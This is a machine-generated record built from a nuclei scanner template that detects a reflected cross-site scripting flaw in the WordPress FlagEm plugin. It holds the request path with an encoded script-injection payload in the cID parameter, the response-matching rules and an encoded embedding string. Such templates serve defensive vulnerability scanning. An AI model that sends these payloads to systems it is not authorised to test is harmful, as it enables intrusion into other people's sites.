# Slot: c8e526fc8caba88c
## Domain
security/nuclei/high

## Invariant
WordPress FlagEm - Cross-Site Scripting

## Context
tags: wordpress, xss, wp-plugin, edb, vuln
cwe: CWE-79
provenance: nuclei-templates/http/vulnerabilities/wordpress/wp-flagem-xss.yaml

## Actions
- mimic:http_request method=GET paths=[]
- mimic:http_request method=GET paths=['{{BaseURL}}/wp-content/plugins/FlagEm/flagit.php?cID=%22%3E%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E']

## Gate
- word part=body values=['/wp-content/plugins/FlagEm/'] cond=or
- word part=body values=['</script><script>alert(document.domain)</script>'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
8fv4/RUH9/75CAf9+goV/+od9AAOBA/j8hP79vvL/ur4+RwH/Qb+Eg0D+wb5+w4G9wAc9/8RAvgYBu0H+P/LJgUT//30BwMAARkPGwXn/f7x/vj2Dvz+Eh8T/d0f/PPzE/jyf/YLCPQU8e73DBAE6xna/d7x/gETBvIUBw0NAA7+EPj2Cf73Aw3+EfMBAv3u+BDrEfzy7SXx8ukaDwkO+Q3z/jb80v0Q9/Lv/gTe+/cFGQwKB/DpFAD/+f4OEwTx8QoRE/oCCuEcE/v/8xEU7wb67QgI8e7/8hsVEuT06oHl9RHk6Qrv/hsfF+bUBQEU1wEM9/T29Qr7JhgV7fIHF+MODvj6CQLpAvbgEf388Q7/EPcFDgYN6P/zAgYDAPQS+QrxIfr8JQMDBQXs9O0NCA4P9f8b+QcgC/fr3vYT8p33ChjyBRjS5gcAB/sABhUF+vsO+vtBJwX8/RIC8fT9HAYRAv7xC/LnE+3s9+sJBRICCwfv/QUIDOYFBQgECAH4

## Metadata
- source: marked
- severity: high
